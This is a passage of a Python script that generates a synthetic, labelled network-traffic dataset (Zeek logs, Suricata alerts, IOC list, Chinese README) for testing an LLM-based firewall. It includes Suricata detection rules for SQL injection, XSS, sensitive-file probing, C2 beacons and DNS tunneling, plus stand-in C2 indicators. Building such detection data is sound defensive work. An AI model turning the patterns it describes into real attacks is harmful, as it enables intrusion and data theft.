    for f in SCAN_FLOWS:
        conn_rows.append([
            zts(f.ts), f.uid, f.src_ip, str(f.src_port), f.dst_ip, str(f.dst_port),
            "tcp", "-", f"{f.duration:.6f}", "0", "0", f.state, "F", "F", "0",
            f.history, str(f.orig_pkts), str(f.orig_ip_bytes), str(f.resp_pkts), str(f.resp_ip_bytes), "-",
        ])
    conn_rows.sort(key=lambda r: float(r[0]))
    write_zeek_log(zdir / "conn.log", "conn", conn_fields, conn_types, conn_rows, open_ts, close_ts)

    # http.log
    http_fields = [
        "ts", "uid", "id.orig_h", "id.orig_p", "id.resp_h", "id.resp_p", "trans_depth",
        "method", "host", "uri", "referrer", "version", "user_agent", "request_body_len",
        "response_body_len", "status_code", "status_msg", "info_code", "info_msg", "tags",
        "username", "password", "proxied", "orig_fuids", "orig_filenames", "orig_mime_types",
        "resp_fuids", "resp_filenames", "resp_mime_types",
    ]
    http_types = [
        "time", "string", "addr", "port", "addr", "port", "count", "string", "string",
        "string", "string", "string", "string", "count", "count", "count", "string",
        "count", "string", "set[enum]", "string", "string", "set[string]",
        "vector[string]", "vector[string]", "vector[string]", "vector[string]",
        "vector[string]", "vector[string]",
    ]
    http_rows: list[list[str]] = []
    for t in HTTP_TXNS:
        http_rows.append([
            zts(t.http_ts), t.uid, t.src_ip, str(t.src_port), t.dst_ip, str(t.dst_port),
            "1", t.method, t.host, t.uri, t.referer or "-", "1.1", t.ua,
            str(len(t.req_body)), str(len(t.resp_body) if t.method != "HEAD" else 0),
            str(t.status), t.resp_reason, "-", "-", "-", "-", "-", "-",
            "-", "-", "-", "-", "-", "-",
        ])
    http_rows.sort(key=lambda r: float(r[0]))
    write_zeek_log(zdir / "http.log", "http", http_fields, http_types, http_rows, open_ts, close_ts)

    # dns.log
    dns_fields = [
        "ts", "uid", "id.orig_h", "id.orig_p", "id.resp_h", "id.resp_p", "proto",
        "trans_id", "rtt", "query", "qclass", "qclass_name", "qtype", "qtype_name",
        "rcode", "rcode_name", "AA", "TC", "RD", "RA", "Z", "answers", "TTLs", "rejected",
    ]
    dns_types = [
        "time", "string", "addr", "port", "addr", "port", "enum", "count", "interval",
        "string", "count", "string", "count", "string", "count", "string", "bool",
        "bool", "bool", "bool", "count", "vector[string]", "vector[interval]", "bool",
    ]
    dns_rows: list[list[str]] = []
    for d in DNS_TXNS:
        rcode_num = 3 if d.rcode == "NXDOMAIN" else 0
        dns_rows.append([
            zts(d.query_ts), d.uid, d.src_ip, str(d.src_port), d.dst_ip, "53", "udp",
            str(d.trans_id), f"{d.resp_ts - d.query_ts:.6f}", d.query, "1", "C_INTERNET",
            str(d.qtype_num), d.qtype, str(rcode_num), d.rcode, "F", "F", "T", "T", "0",
            ",".join(d.answers) if d.answers else "-",
            ",".join(str(x) for x in d.ttls) if d.ttls else "-", "F",
        ])
    dns_rows.sort(key=lambda r: float(r[0]))
    write_zeek_log(zdir / "dns.log", "dns", dns_fields, dns_types, dns_rows, open_ts, close_ts)


def eve_http_ctx(t: HttpTxn) -> dict[str, Any]:
    ctx: dict[str, Any] = {
        "hostname": t.host,
        "url": t.uri,
        "http_user_agent": t.ua,
        "http_method": t.method,
        "protocol": "HTTP/1.1",
        "status": t.status,
        "length": len(t.resp_body) if t.method != "HEAD" else 0,
    }
    if t.referer:
        ctx["http_refer"] = t.referer
    if t.content_type_req:
        ctx["http_content_type"] = t.content_type_req
    return ctx


def eve_dns_ctx(d: DnsTxn, kind: str) -> dict[str, Any]:
    ctx: dict[str, Any] = {
        "version": 2,
        "type": kind,
        "id": d.trans_id,
        "flags": "RD" if kind == "query" else "QR RD RA",
        "rrtype": d.qtype,
        "rcode": "NOERROR" if kind == "query" else d.rcode,
        "queries": [{"type": d.qtype, "name": d.query}],
    }
    if kind == "answer" and d.answers:
        ctx["answers"] = [
            {"type": d.qtype, "name": d.query, "ttl": d.ttls[i] if i < len(d.ttls) else 60,
             "rdata": ans}
            for i, ans in enumerate(d.answers)
        ]
        ctx["grouped"] = {}
    return ctx


def write_suricata(out: Path) -> None:
    sdir = out / "suricata"
    sdir.mkdir(parents=True, exist_ok=True)
    events: list[dict[str, Any]] = []
    alerted_flows = {a["flow_id"] for a in ALERTS}

    # HTTP transactions + one flow event each.
    for t in HTTP_TXNS:
        s = t.stats
        events.append({
            "timestamp": iso_utc(t.http_ts),
            "flow_id": t.flow_id,
            "in_iface": "eth0",
            "event_type": "http",
            "src_ip": t.src_ip,
            "src_port": t.src_port,
            "dest_ip": t.dst_ip,
            "dest_port": t.dst_port,
            "proto": "TCP",
            "app_proto": "http",
            "pkt_src": "wire/pcap",
            "community_id": t.community_id,
            "tx_id": 0,
            "http": eve_http_ctx(t),
        })
        events.append({
            "timestamp": iso_utc(s["conn_end"]),
            "flow_id": t.flow_id,
            "in_iface": "eth0",
            "event_type": "flow",
            "src_ip": t.src_ip,
            "src_port": t.src_port,
            "dest_ip": t.dst_ip,
            "dest_port": t.dst_port,
            "proto": "TCP",
            "app_proto": "http",
            "pkt_src": "wire/pcap",
            "community_id": t.community_id,
            "flow": {
                "pkts_toserver": s["orig_pkts"],
                "pkts_toclient": s["resp_pkts"],
                "bytes_toserver": s["orig_bytes"],
                "bytes_toclient": s["resp_bytes"],
                "start": iso_utc(s["conn_start"]),
                "end": iso_utc(s["conn_end"]),
                "age": int(max(0, s["duration"])),
                "state": "closed",
                "reason": "fin",
                "alerted": t.flow_id in alerted_flows,
            },
        })

    # DNS query/answer + flow.
    for d in DNS_TXNS:
        for kind in ("query", "answer"):
            events.append({
                "timestamp": iso_utc(d.query_ts if kind == "query" else d.resp_ts),
                "flow_id": d.flow_id,
                "in_iface": "eth0",
                "event_type": "dns",
                "src_ip": d.src_ip,
                "src_port": d.src_port,
                "dest_ip": d.dst_ip,
                "dest_port": 53,
                "proto": "UDP",
                "app_proto": "dns",
                "pkt_src": "wire/pcap",
                "community_id": d.community_id,
                "dns": eve_dns_ctx(d, kind),
            })
        events.append({
            "timestamp": iso_utc(d.resp_ts),
            "flow_id": d.flow_id,
            "in_iface": "eth0",
            "event_type": "flow",
            "src_ip": d.src_ip,
            "src_port": d.src_port,
            "dest_ip": d.dst_ip,
            "dest_port": 53,
            "proto": "UDP",
            "app_proto": "dns",
            "pkt_src": "wire/pcap",
            "community_id": d.community_id,
            "flow": {
                "pkts_toserver": 1,
                "pkts_toclient": 1,
                "bytes_toserver": d.query_len,
                "bytes_toclient": d.resp_len,
                "start": iso_utc(d.query_ts),
                "end": iso_utc(d.resp_ts),
                "age": 0,
                "state": "closed",
                "reason": "timeout",
                "alerted": d.flow_id in alerted_flows,
            },
        })

    # Scan flows.
    for f in SCAN_FLOWS:
        events.append({
            "timestamp": iso_utc(f.ts + f.duration),
            "flow_id": f.flow_id,
            "in_iface": "eth0",
            "event_type": "flow",
            "src_ip": f.src_ip,
            "src_port": f.src_port,
            "dest_ip": f.dst_ip,
            "dest_port": f.dst_port,
            "proto": "TCP",
            "app_proto": "failed",
            "pkt_src": "wire/pcap",
            "community_id": f.community_id,
            "flow": {
                "pkts_toserver": f.orig_pkts,
                "pkts_toclient": f.resp_pkts,
                "bytes_toserver": 0,
                "bytes_toclient": 0,
                "start": iso_utc(f.ts),
                "end": iso_utc(f.ts + f.duration),
                "age": 0,
                "state": "closed",
                "reason": "rst",
                "alerted": f.flow_id in alerted_flows,
            },
        })

    # Alerts.
    for a in ALERTS:
        ev: dict[str, Any] = {
            "timestamp": iso_utc(a["ts"]),
            "flow_id": a["flow_id"],
            "in_iface": "eth0",
            "event_type": "alert",
            "src_ip": a["src_ip"],
            "src_port": a["src_port"],
            "dest_ip": a["dst_ip"],
            "dest_port": a["dst_port"],
            "proto": a["proto"],
            "app_proto": a["app_proto"],
            "pkt_src": "wire/pcap",
            "community_id": a["community_id"],
            "alert": {
                "action": "allowed",
                "gid": 1,
                "signature_id": a["sid"],
                "rev": 1,
                "signature": a["signature"],
                "category": a["category"],
                "severity": a["severity"],
            },
        }
        if a["http"]:
            ev["http"] = a["http"]
        if a["dns"]:
            ev["dns"] = a["dns"]
        events.append(ev)

    events.sort(key=lambda e: (e["timestamp"], e["event_type"]))
    with (sdir / "eve.json").open("w", encoding="utf-8") as fh:
        for ev in events:
            fh.write(json.dumps(ev, ensure_ascii=False, separators=(",", ":")) + "\n")

    # fast.log
    lines = []
    for a in sorted(ALERTS, key=lambda x: x["ts"]):
        dt = datetime.fromtimestamp(a["ts"], CST)
        stamp = dt.strftime("%m/%d/%Y-%H:%M:%S.") + f"{dt.microsecond:06d}"
        proto = a["proto"]
        lines.append(
            f"{stamp}  [**] [1:{a['sid']}:1] {a['signature']} [**] "
            f"[Classification: {a['category']}] [Priority: {a['severity']}] "
            f"{{{proto}}} {a['src_ip']}:{a['src_port']} -> {a['dst_ip']}:{a['dst_port']}"
        )
    (sdir / "fast.log").write_text("\n".join(lines) + "\n", encoding="utf-8")


def write_labels(out: Path) -> None:
    ldir = out / "labels"
    ldir.mkdir(parents=True, exist_ok=True)
    http_sorted = sorted(HTTP_TXNS, key=lambda t: t.ts)
    for i, t in enumerate(http_sorted, 1):
        t.http_id = f"HTTP-{i:04d}"
    with (ldir / "http_labels.jsonl").open("w", encoding="utf-8") as fh:
        for t in http_sorted:
            row = {
                "http_id": t.http_id,
                "ts": iso_cst(t.ts),
                "http_ts": iso_cst(t.http_ts),
                "src_ip": t.src_ip,
                "src_port": t.src_port,
                "dst_ip": t.dst_ip,
                "dst_port": t.dst_port,
                "method": t.method,
                "host": t.host,
                "uri": t.uri,
                "status": t.status,
                "request_body_len": len(t.req_body),
                "response_body_len": len(t.resp_body),
                "user_agent": t.ua,
                "referer": t.referer,
                "scenario": t.scenario,
                "label": t.label,
                "attack_type": t.attack_type,
                "attack_succeeded": t.success,
                "severity": t.severity,
                "note": t.note,
                "zeek_uid": t.uid,
                "suricata_flow_id": t.flow_id,
                "request_id": t.request_id,
                "flow_key": f"{t.src_ip}:{t.src_port}->{t.dst_ip}:{t.dst_port}/tcp",
            }
            fh.write(json.dumps(row, ensure_ascii=False) + "\n")

    dns_sorted = sorted(DNS_TXNS, key=lambda d: d.query_ts)
    for i, d in enumerate(dns_sorted, 1):
        d.dns_id = f"DNS-{i:04d}"
    with (ldir / "dns_labels.jsonl").open("w", encoding="utf-8") as fh:
        for d in dns_sorted:
            row = {
                "dns_id": d.dns_id,
                "ts": iso_cst(d.query_ts),
                "src_ip": d.src_ip,
                "src_port": d.src_port,
                "dst_ip": d.dst_ip,
                "dst_port": 53,
                "query": d.query,
                "qtype": d.qtype,
                "rcode": d.rcode,
                "answers": d.answers,
                "scenario": d.scenario,
                "label": d.label,
                "attack_type": d.attack_type,
                "attack_succeeded": d.success,
                "note": d.note,
                "zeek_uid": d.uid,
                "suricata_flow_id": d.flow_id,
            }
            fh.write(json.dumps(row, ensure_ascii=False) + "\n")

    # compact CSV summary by scenario
    from collections import Counter
    http_counts = Counter(t.scenario for t in HTTP_TXNS)
    dns_counts = Counter(d.scenario for d in DNS_TXNS)
    with (ldir / "summary.csv").open("w", encoding="utf-8-sig", newline="") as fh:
        fh.write("layer,scenario,count,label,attack_type\n")
        for k in ("benign", "port_scan", "brute_force", "sql_injection", "xss", "abnormal_outbound"):
            sample = next(t for t in HTTP_TXNS if t.scenario == k)
            fh.write(f"http,{k},{http_counts[k]},{sample.label},{sample.attack_type}\n")
        for k in ("dns_dga", "dns_tunneling", "c2_resolution", "benign_dns"):
            sample = next(d for d in DNS_TXNS if d.scenario == k)
            fh.write(f"dns,{k},{dns_counts[k]},{sample.label},{sample.attack_type}\n")


def write_iocs(out: Path) -> None:
    idir = out / "ioc"
    idir.mkdir(parents=True, exist_ok=True)
    (idir / "iocs.txt").write_text(
        "# IPs\n"
        "198.51.100.66  # cdn-sync.example.net C2\n"
        "198.51.100.23  # port scanner\n"
        "198.51.100.45\n"
        "198.51.100.46\n"
        "198.51.100.47\n"
        "198.51.100.77  # SQLi\n"
        "198.51.100.90\n"
        "198.51.100.91\n"
        "203.0.113.45\n"
        "203.0.113.60\n"
        "192.0.2.88\n"
        "# Domains\n"
        "cdn-sync.example.net\n"
        "t.untrusted.example\n"
        "# URL paths\n"
        "/api/v1/upload\n"
        "/api/v1/telemetry\n"
        "/.env\n",
        encoding="utf-8",
    )


def write_rules(out: Path) -> None:
    sdir = out / "suricata"
    sdir.mkdir(parents=True, exist_ok=True)
    rules = r'''# Synthetic lab rules for the 200-transaction HTTP dataset.
# All addresses are RFC 5737 / RFC 1918 documentation or private ranges.
# Run: suricata -r pcap/http_mixed_200.pcap -S suricata/local.rules -l suricata-run

alert tcp any any -> any any (msg:"ET SCAN NMAP TCP SYN Scan"; flags:S; threshold: type both, track by_src, count 25, seconds 10; classtype:attempted-recon; sid:1000001; rev:1;)

alert http any any -> any any (msg:"ET WEB_SPECIFIC_APPS Sensitive File Access"; flow:to_server,established; http.uri; content:"/.env"; nocase; classtype:attempted-recon; sid:1000002; rev:1;)
alert http any any -> any any (msg:"ET WEB_SPECIFIC_APPS Sensitive File Access"; flow:to_server,established; http.uri; content:"/.git/config"; nocase; classtype:attempted-recon; sid:1000006; rev:1;)
alert http any any -> any any (msg:"ET WEB_SPECIFIC_APPS Web Server Status Access"; flow:to_server,established; http.uri; content:"/nginx_status"; nocase; classtype:attempted-recon; sid:1000003; rev:1;)
alert http any any -> any any (msg:"ET WEB_SPECIFIC_APPS phpMyAdmin Access"; flow:to_server,established; http.uri; content:"/phpmyadmin"; nocase; classtype:attempted-recon; sid:1000004; rev:1;)
alert http any any -> any any (msg:"ET WEB_SPECIFIC_APPS API Documentation Exposure"; flow:to_server,established; http.uri; content:"/v2/api-docs"; nocase; classtype:attempted-recon; sid:1000005; rev:1;)

alert http any any -> any any (msg:"ET WEB Auth Brute Force Login Attempt"; flow:to_server,established; http.method; content:"POST"; http.uri; content:"/login"; threshold: type both, track by_src, count 5, seconds 60; classtype:attempted-admin; sid:1000010; rev:1;)
alert http any any -> any any (msg:"ET POLICY Successful Login After Multiple Failures"; flow:to_server,established; http.method; content:"POST"; http.uri; content:"/login"; http.stat_code; content:"302"; classtype:potentially-bad-traffic; sid:1000011; rev:1;)

alert http any any -> any any (msg:"ET WEB_SERVER SQL Injection Attempt (UNION SELECT)"; flow:to_server,established; http.uri; content:"union"; nocase; content:"select"; nocase; distance:0; classtype:web-application-attack; sid:1000020; rev:1;)
alert http any any -> any any (msg:"ET WEB_SERVER SQL Injection Attempt (Time Based)"; flow:to_server,established; http.uri; pcre:"/(sleep|benchmark|waitfor)/i"; classtype:web-application-attack; sid:1000021; rev:1;)
alert http any any -> any any (msg:"ET WEB_SERVER SQL Injection Attempt (Error Based)"; flow:to_server,established; http.uri; pcre:"/(extractvalue|updatexml|order%20by)/i"; classtype:web-application-attack; sid:1000022; rev:1;)
alert http any any -> any any (msg:"ET WEB_SERVER SQL Injection Attempt (Boolean/Tautology)"; flow:to_server,established; http.uri; pcre:"/(%27|\x27)\s*(or|and)\s*/i"; classtype:web-application-attack; sid:1000023; rev:1;)

alert http any any -> any any (msg:"ET WEB_SERVER XSS Attempt (Script Tag)"; flow:to_server,established; http.uri; content:"<script"; nocase; classtype:web-application-attack; sid:1000024; rev:1;)
alert http any any -> any any (msg:"ET WEB_SERVER XSS Attempt (Event Handler)"; flow:to_server,established; http.uri; pcre:"/(onerror|onload|ontoggle|onfocus)/i"; classtype:web-application-attack; sid:1000025; rev:1;)

alert http any any -> any any (msg:"ET TROJAN Generic CnC Beacon (cdn-sync)"; flow:to_server,established; http.host; content:"cdn-sync.example.net"; nocase; classtype:trojan-activity; sid:1000030; rev:1;)
alert http any any -> any any (msg:"ET POLICY Large HTTP POST to Rare External Host"; flow:to_server,established; http.method; content:"POST"; http.uri; content:"/api/v1/upload"; classtype:policy-violation; sid:1000031; rev:1;)

alert dns any any -> any any (msg:"ET DNS Query to Suspicious TLD"; dns.query; pcre:"/\.(top|xyz|biz|click)$/i"; classtype:potentially-bad-traffic; sid:1000040; rev:1;)
alert dns any any -> any any (msg:"ET DNS Potential DNS Tunneling (Long TXT Query)"; dns.query; content:"t.untrusted.example"; nocase; classtype:policy-violation; sid:1000041; rev:1;)
alert dns any any -> any any (msg:"ET DNS Excessive NXDOMAIN Responses"; dns.query; threshold: type both, track by_src, count 20, seconds 60; classtype:potentially-bad-traffic; sid:1000042; rev:1;)
alert dns any any -> any any (msg:"ET DNS Query to Known C2 Domain"; dns.query; content:"cdn-sync.example.net"; nocase; classtype:trojan-activity; sid:1000043; rev:1;)
'''
    (sdir / "local.rules").write_text(rules, encoding="utf-8")


def write_manifest(out: Path) -> None:
    files = []
    for p in sorted(out.rglob("*")):
        if p.is_file() and p.name != "manifest.json":
            data = p.read_bytes()
            files.append({
                "path": p.relative_to(out).as_posix(),
                "bytes": len(data),
                "sha256": hashlib.sha256(data).hexdigest(),
            })
    http_counts: dict[str, int] = {}
    for t in HTTP_TXNS:
        http_counts[t.scenario] = http_counts.get(t.scenario, 0) + 1
    dns_counts: dict[str, int] = {}
    for d in DNS_TXNS:
        dns_counts[d.scenario] = dns_counts.get(d.scenario, 0) + 1
    manifest = {
        "dataset": "llm-powered-firewall synthetic HTTP traffic fixture",
        "version": "1.0.0",
        "generated_at": iso_cst(datetime.now(CST).timestamp()),
        "time_range": {
            "start": iso_cst(min(t.ts for t in HTTP_TXNS + DNS_TXNS)),
            "end": iso_cst(max(t.stats.get("conn_end", t.ts) if isinstance(t, HttpTxn) else t.resp_ts for t in HTTP_TXNS + DNS_TXNS)),
        },
        "counts": {
            "http_transactions": len(HTTP_TXNS),
            "dns_transactions": len(DNS_TXNS),
            "tcp_scan_flows": len(SCAN_FLOWS),
            "suricata_alerts": len(ALERTS),
            "http_scenarios": http_counts,
            "dns_scenarios": dns_counts,
        },
        "scenario_legend": {
            "benign": "正常浏览、API 调用、登录、下单",
            "port_scan": "SYN 扫描 + Web 路径探测",
            "brute_force": "登录接口弱口令/撞库",
            "sql_injection": "布尔、UNION、报错、时间盲注",
            "xss": "反射型/存储型 XSS 载荷",
            "abnormal_outbound": "周期性 C2 心跳 + 大体积 Base64 外传",
            "dns_dga": "DGA 随机域名，大量 NXDOMAIN",
            "dns_tunneling": "长随机标签 TXT 查询",
            "c2_resolution": "C2 域名解析",
            "benign_dns": "正常域名解析基线",
        },
        "files": files,
    }
    (out / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2), encoding="utf-8")


def write_readme(out: Path) -> None:
    http_counts: dict[str, int] = {}
    for t in HTTP_TXNS:
        http_counts[t.scenario] = http_counts.get(t.scenario, 0) + 1
    dns_counts: dict[str, int] = {}
    for d in DNS_TXNS:
        dns_counts[d.scenario] = dns_counts.get(d.scenario, 0) + 1
    text = f"""# LLM-Powered Firewall 合成流量数据集

本目录包含 **200 条 HTTP 事务**，覆盖 6 类场景，同时包含 DNS 异常（DGA、DNS 隧道）
与异常外联（C2 心跳、数据外传）。数据是协议正确的合成流量，所有公网 IP 使用
RFC 5737 文档地址，域名使用 `.example` / `.example.net` / `.example.org`
保留域名，不含真实用户数据或可执行恶意代码。

## 1. 关键事实

| 项目 | 数量 |
| --- | ---: |
| HTTP 事务 | **{len(HTTP_TXNS)}** |
| DNS 事务 | {len(DNS_TXNS)} |
| TCP 扫描流（SYN） | {len(SCAN_FLOWS)} |
| Suricata 告警 | {len(ALERTS)} |
| 时间范围 | 2026-11-15 09:00 – 10:15（Asia/Shanghai） |
| 抓包文件 | `pcap/http_mixed_200.pcap` |

HTTP 场景分布：

| scenario | 条数 | 说明 |
| --- | ---: | --- |
| `benign` | {http_counts.get('benign', 0)} | 正常浏览、搜索、API、登录、下单、静态资源、健康检查 |
| `port_scan` | {http_counts.get('port_scan', 0)} | 150 个 SYN 探测 + 20 个 Web 路径探测（`/.env`、`/v2/api-docs` 等） |
| `brute_force` | {http_counts.get('brute_force', 0)} | 3 个源 IP 对 `/login` 的弱口令/撞库，含 401、429、1 次 302 成功 |
| `sql_injection` | {http_counts.get('sql_injection', 0)} | 布尔、UNION、报错、时间盲注；含 WAF 403 与 500 错误 |
| `xss` | {http_counts.get('xss', 0)} | 反射型/存储型载荷；含 WAF 403、反射 200、存储 201 |
| `abnormal_outbound` | {http_counts.get('abnormal_outbound', 0)} | 25 次 60s 周期 C2 心跳，其中 5 次大体积 Base64 上传 |

DNS 场景（额外，不计入 200 条 HTTP）：

| scenario | 条数 | 说明 |
| --- | ---: | --- |
| `dns_dga` | {dns_counts.get('dns_dga', 0)} | 30 个随机 DGA 域名，NXDOMAIN |
| `dns_tunneling` | {dns_counts.get('dns_tunneling', 0)} | 20 个长随机标签 TXT 查询，疑似隧道外传 |
| `c2_resolution` | {dns_counts.get('c2_resolution', 0)} | `cdn-sync.example.net` 解析到 C2 IP |
| `benign_dns` | {dns_counts.get('benign_dns', 0)} | 正常 A/AAAA 解析基线 |

## 2. 目录结构

```
llm-powered-firewall_data/
├─ pcap/
│  └─ http_mixed_200.pcap          # Suricata/Zeek 原生输入；含 TCP 握手、HTTP、DNS、SYN 扫描
├─ coraza/
│  ├─ http_requests.jsonl          # 175 条入站 HTTP 完整请求（Coraza 输入）
│  ├─ expected_labels.jsonl        # 175 条评估答案（不要喂给 Coraza）
│  └─ README.md                    # Coraza 输入说明
├─ suricata/
│  ├─ eve.json                     # 预生成 EVE JSON（http/flow/dns/alert）
│  ├─ fast.log                     # 告警摘要
│  └─ local.rules                  # 本数据集配套的 20 条 Suricata 规则
├─ zeek/
│  ├─ conn.log                     # TCP/UDP 连接（HTTP + DNS + 扫描）
│  ├─ http.log                     # 200 条 HTTP 事务
│  └─ dns.log                      # 60 条 DNS 事务
├─ labels/
│  ├─ http_labels.jsonl            # 200 条 HTTP 标签（场景/攻击类型/成功与否/五元组/uid/flow_id）
│  ├─ dns_labels.jsonl             # 60 条 DNS 标签
│  └─ summary.csv                  # 场景计数
├─ ioc/
│  └─ iocs.txt                     # 本数据集使用的恶意 IP/域名/路径
├─ generator/
│  ├─ generate_dataset.py          # 可复现生成脚本（scapy）
│  ├─ extract_coraza_requests.py   # 从 pcap 重组 175 条入站 HTTP 请求
│  ├─ validate_dataset.py          # pcap/EVE/Zeek/标签一致性校验
│  └─ requirements.txt             # scapy
├─ manifest.json                   # 计数、时间范围、文件 SHA256
└─ README.md
```

## 3. 原生格式说明

### 3.1 pcap（真正的原生输入）

`pcap/http_mixed_200.pcap` 是标准 libpcap 文件，包含 Ethernet/IP/TCP/UDP、
完整 TCP 三次握手、HTTP 请求/响应、DNS 查询/响应、SYN 扫描与 RST。可直接运行：

```bash
# Suricata 离线
suricata -r pcap/http_mixed_200.pcap -S suricata/local.rules -l suricata-run

# Zeek 离线（在空目录中执行，避免覆盖随附日志）
mkdir zeek-run && cd zeek-run
zeek -r ../pcap/http_mixed_200.pcap
```

> 重新跑 IDS 后，日志中的 `flow_id`、`uid`、时间戳会由引擎重新生成，
> 不会与随附的预生成日志逐字节相同；五元组、HTTP 请求/响应内容和场景保持一致。

### 3.2 Coraza 内联输入（从 pcap 派生）

`coraza/http_requests.jsonl` 包含 **175 条入站 HTTP 完整请求**，目标均为
`203.0.113.80`，用于 nginx + Coraza 内联检测。生成方式：

```bash
python generator/extract_coraza_requests.py .
```

该脚本对 pcap 做 TCP 流重组和 HTTP 解析，过滤 `dst_ip=203.0.113.80`，
保留 method、URI、headers、body、`X-Request-ID` 和五元组；不包含 25 条异常外联、
150 条 SYN 扫描和 60 条 DNS。`coraza/expected_labels.jsonl` 是这 175 条的评估答案，
**不要喂给 Coraza**。

### 3.3 Suricata EVE JSON

`suricata/eve.json` 每行一个 JSON 对象，包含：
`http`（200 条，一条事务一条）、`flow`、`dns`（query/answer）、`alert`。
字段命名遵循 Suricata 7 EVE schema；`community_id` 为 Community ID v1。

### 3.4 Zeek TSV

`*.log` 使用 Zeek 原生 TSV 头：

```
#separator \\x09
#set_separator\t,
#empty_field\t(empty)
#unset_field\t-
#path\t...
#fields\t...
#types\t...
```

`conn.log` / `http.log` / `dns.log` 的字段顺序与 Zeek 5.x/6.x/7.x 默认脚本一致。

## 4. 场景时间线

| 时间（CST） | 事件 |
| --- | --- |
| 09:00 – 09:44 | 80 条正常业务流量，混有健康检查与搜索引擎爬虫 |
| 09:10:00 – 09:10:12 | `198.51.100.23` 对 `203.0.113.80` 的 150 个端口 SYN 扫描 |
| 09:10:14 – 09:10:48 | 同一源 IP 的 20 个 Web 路径探测 |
| 09:15 – 09:17 | 3 个源 IP 对 `/login` 的 30 次登录尝试 |
| 09:22 – 09:27 | 25 条 SQL 注入请求（含 5 秒时间盲注） |
| 09:30 – 09:33 | 20 条 XSS 请求 |
| 09:35 – 09:40 | 30 条 DGA 查询，全部 NXDOMAIN |
| 09:41 – 09:46 | 20 条长 TXT 查询，疑似 DNS 隧道 |
| 09:48 – 10:13 | `10.20.30.77` 每 60 秒 C2 心跳，后 5 次大体积上传 |

## 5. 标签字段

`labels/http_labels.jsonl` 每行：

| 字段 | 说明 |
| --- | --- |
| `http_id` | `HTTP-0001` … `HTTP-0200`，按时间排序 |
| `ts` / `http_ts` | 连接开始 / HTTP 请求时间（+08:00） |
| `src_ip` / `src_port` / `dst_ip` / `dst_port` | 五元组 |
| `method` / `host` / `uri` / `status` | HTTP 事务 |
| `scenario` | 6 类场景之一 |
| `label` | `benign` / `malicious` |
| `attack_type` | `none` / `scan` / `brute_force` / `sql_injection` / `xss` / `c2` / `exfiltration` |
| `attack_succeeded` | `yes` / `no` / `unknown` |
| `severity` | 0–3，0 为正常 |
| `zeek_uid` / `suricata_flow_id` | 与预生成日志对齐的关联键 |
| `request_id` | HTTP `X-Request-ID`，用于跨源关联 |
| `flow_key` | `src:sport->dst:dport/tcp` |

## 6. 使用建议

1. **LLM 研判评估**：按 `labels/http_labels.jsonl` 的 `scenario` 做分层抽样，
   把 `suricata/eve.json` 的 `alert` + 同 `flow_id` 的 `http` + `zeek/conn.log`
   摘要组装成证据包。
2. **检测规则回归**：用 `suricata/local.rules` 跑 pcap，检查扫描、暴力破解、
   SQLi、XSS、C2、DNS 隧道是否触发；`fast.log` 可作为预期告警参考。
3. **关联验证**：用 `flow_id` / `uid` / `request_id` 检查 Suricata、Zeek、
   HTTP 标签三源能否在 ±1s 内对齐。
4. **阈值调参**：扫描 150 流/12s、暴力破解 10 次/源、C2 60s 周期、
   DGA 30 次/5min，可直接用于统计检测的初始阈值。

## 7. 复现与校验

```bash
python -m pip install scapy
python generator/generate_dataset.py --out .
python generator/extract_coraza_requests.py .

# 校验 pcap、EVE、Zeek、标签与 manifest（应输出 PASS）
python generator/validate_dataset.py .
```

脚本使用固定随机种子 `20261115`，重复运行应产生相同内容（时间戳中的
`generated_at` 除外）。

## 8. 安全与合规

- 所有 IP 均为 RFC 5737 文档地址或 RFC 1918 私网地址。
- 所有域名均为 `.example` / `.example.net` / `.example.org` 保留域名。
- 载荷为检测用合成字符串，不包含可执行恶意代码、真实凭据或个人信息。
- 数据仅用于本地检测、规则回归与 LLM 研判评测。
"""
    (out / "README.md").write_text(text, encoding="utf-8")


def write_pcap(out: Path) -> None:
    pdir = out / "pcap"
    pdir.mkdir(parents=True, exist_ok=True)
    # Deterministic global ordering: timestamps then generation sequence.
    ordered = sorted(enumerate(ALL_PACKETS), key=lambda x: (round(float(x[1].time), 6), x[0]))
    wrpcap(str(pdir / "http_mixed_200.pcap"), [p for _, p in ordered])


# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("--out", default=str(Path(__file__).resolve().parent.parent / "dataset"))
    args = parser.parse_args()
    out = Path(args.out).resolve()
    out.mkdir(parents=True, exist_ok=True)

    build_benign()
    build_port_scan()
    build_bruteforce()
    build_sqli()
    build_xss()
    build_outbound()
    build_dns()

    assert len(HTTP_TXNS) == 200, f"expected 200 HTTP txns, got {len(HTTP_TXNS)}"
    assert len(DNS_TXNS) == 60, f"expected 60 DNS txns, got {len(DNS_TXNS)}"
    assert len(SCAN_FLOWS) == 150, f"expected 150 scan flows, got {len(SCAN_FLOWS)}"

    for txn in HTTP_TXNS:
        ALL_PACKETS.extend(build_http_packets(txn))
    build_alerts()

    write_pcap(out)
    write_zeek(out)
    write_suricata(out)
    write_labels(out)
    write_iocs(out)
    write_rules(out)
    write_readme(out)
    write_manifest(out)

    print(f"OUT={out}")
    print(f"HTTP={len(HTTP_TXNS)} DNS={len(DNS_TXNS)} SCAN={len(SCAN_FLOWS)} "
          f"ALERTS={len(ALERTS)} PACKETS={len(ALL_PACKETS)}")
    for p in sorted(out.rglob("*")):
        if p.is_file():
            print(f"{p.relative_to(out)}  {p.stat().st_size}")


if __name__ == "__main__":
    main()
